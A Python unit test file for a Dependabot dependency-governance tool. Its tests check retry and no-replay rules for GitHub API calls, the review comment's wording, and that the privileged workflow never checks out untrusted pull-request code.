    def test_schedule_reconciliation_isolates_failures(self) -> None:
        pulls = [{"number": 1}, {"number": 2}, {"number": 3}]
        visited: list[int] = []

        def processor(pull: dict) -> str:
            visited.append(pull["number"])
            if pull["number"] == 2:
                raise RuntimeError("boom")
            return "ok"

        results, failures = reconcile_independently(pulls, processor)
        self.assertEqual(visited, [1, 2, 3])
        self.assertEqual([number for number, _ in results], [1, 3])
        self.assertEqual(failures, [(2, "boom")])

    def test_comment_documents_safety_boundary(self) -> None:
        base, _, pull, commit = canonical_fixture()
        assessment = Assessment(
            pull=pull,
            base_sha=base,
            files=[{"filename": "package.json"}],
            ecosystem="npm",
            provenance={"eligible": True, "reasons": [], "commit": commit},
            metadata={"eligible": True, "reasons": [], "metadata": []},
            semantic={"eligible": False, "reasons": ["unqualified dependency"], "changes": []},
            qualification={
                "allSuccess": False,
                "anyFailed": False,
                "qualifications": [
                    {**item, "state": "not-evaluated", "runId": None}
                    for item in CONFIG["requiredWorkflows"]
                ],
            },
        )
        body = render_comment(assessment, CONFIG)
        self.assertIn("owner-authenticated approval", body)
        self.assertIn("requalified on its exact resulting main commit", body)
        self.assertIn("MANUAL / WAIT", body)

    def test_privileged_workflow_never_checks_out_dependabot_head(self) -> None:
        workflow = (
            ROOT / ".github" / "workflows" / "dependency-governance.yml"
        ).read_text(encoding="utf-8")
        self.assertIn("push:", workflow)
        self.assertNotRegex(workflow, r"(?m)^\s*pull_request_target:")
        self.assertRegex(workflow, r"(?m)^  pull_request:\s*$")
        self.assertRegex(workflow, r"(?m)^  push:\s*$")
        self.assertRegex(workflow, r"(?m)^  workflow_dispatch:\s*$")
        self.assertIn("workflow_run:", workflow)
        self.assertIn("schedule:", workflow)
        self.assertIn("ref: ${{ github.event.repository.default_branch }}", workflow)
        self.assertIn("persist-credentials: false", workflow)
        self.assertNotRegex(workflow, r"ref:\s*\$\{\{\s*github\.event\.pull_request\.head")
        self.assertNotRegex(workflow, r"ref:\s*\$\{\{\s*github\.event\.workflow_run\.head_sha")
        self.assertIn("|| 'reconcile'", workflow)
        self.assertIn("DEPENDABOT_OWNER_TOKEN", workflow)
        self.assertIn("timeout-minutes: 30", workflow)


class GovernanceGetRetryTests(unittest.TestCase):
    def setUp(self) -> None:
        self.api = GitHubApi("fixture-token", "portyu9/qa-automation-api-postman-newman", 2)

    @staticmethod
    def server_error(status: int) -> urllib.error.HTTPError:
        return urllib.error.HTTPError(
            "https://api.github.com/user",
            status,
            "fixture",
            {},
            io.BytesIO(b"fixture server error"),
        )

    def test_transient_get_recovers_with_exact_bearer_identity(self) -> None:
        for status in (500, 502, 503, 504):
            with (
                self.subTest(status=status),
                patch(
                    "dependency_governance.urllib.request.urlopen",
                    side_effect=[self.server_error(status), io.BytesIO(b'{"login":"owner"}')],
                ) as urlopen,
                patch("dependency_governance.time.sleep") as sleep,
            ):
                result = self.api.get("https://api.github.com/user")
                self.assertEqual(result, {"login": "owner"})
                self.assertEqual(urlopen.call_count, 2)
                self.assertEqual(sleep.call_count, 1)
                self.assertEqual(sleep.call_args.args[0], 0.25)
                request = urlopen.call_args.args[0]
                self.assertEqual(request.get_method(), "GET")
                self.assertEqual(request.get_header("Authorization"), "Bearer fixture-token")

    def test_exhausted_get_is_bounded_and_fails_closed(self) -> None:
        with (
            patch(
                "dependency_governance.urllib.request.urlopen",
                side_effect=[self.server_error(500) for _ in range(3)],
            ) as urlopen,
            patch("dependency_governance.time.sleep") as sleep,
            self.assertRaisesRegex(GovernanceError, r"failed \(500\)"),
        ):
            self.api.get("/pulls/17")
        self.assertEqual(urlopen.call_count, 3)
        self.assertEqual([c.args[0] for c in sleep.call_args_list], [0.25, 0.5])

    def test_policy_and_rate_limit_get_errors_never_retry(self) -> None:
        for status in (400, 401, 403, 404, 409, 422, 429):
            with (
                self.subTest(status=status),
                patch(
                    "dependency_governance.urllib.request.urlopen",
                    side_effect=self.server_error(status),
                ) as urlopen,
                patch("dependency_governance.time.sleep") as sleep,
                self.assertRaises(GovernanceError),
            ):
                self.api.get("/pulls/17")
            self.assertEqual(urlopen.call_count, 1)
            sleep.assert_not_called()

    def test_post_patch_and_put_never_replay_even_on_http_500(self) -> None:
        for method in ("POST", "PATCH", "PUT"):
            with (
                self.subTest(method=method),
                patch(
                    "dependency_governance.urllib.request.urlopen",
                    side_effect=self.server_error(500),
                ) as urlopen,
                patch("dependency_governance.time.sleep") as sleep,
                self.assertRaises(GovernanceError),
            ):
                self.api.request(method, "/pulls/17", {"event": "APPROVE"})
            self.assertEqual(urlopen.call_count, 1)
            self.assertEqual(urlopen.call_args.args[0].get_method(), method)
            sleep.assert_not_called()



class ProtectedGovernanceRefTests(unittest.TestCase):
    def test_manual_and_automated_privileged_wakes_require_current_main(self) -> None:
        workflow = (Path(__file__).resolve().parents[1] / "workflows" / "dependency-governance.yml").read_text(
            encoding="utf-8"
        )
        self.assertEqual(
            workflow.split("\n  govern:\n", 1)[1].split("    runs-on:", 1)[0].strip(),
            "\n".join(
                (
                    "name: govern-dependabot",
                    "    if: >-",
                    "      github.event_name != 'pull_request' &&",
                    "      github.ref == 'refs/heads/main' &&",
                    "      github.event.repository.default_branch == 'main'",
                )
            ),
        )



if __name__ == "__main__":
    unittest.main(verbosity=2)
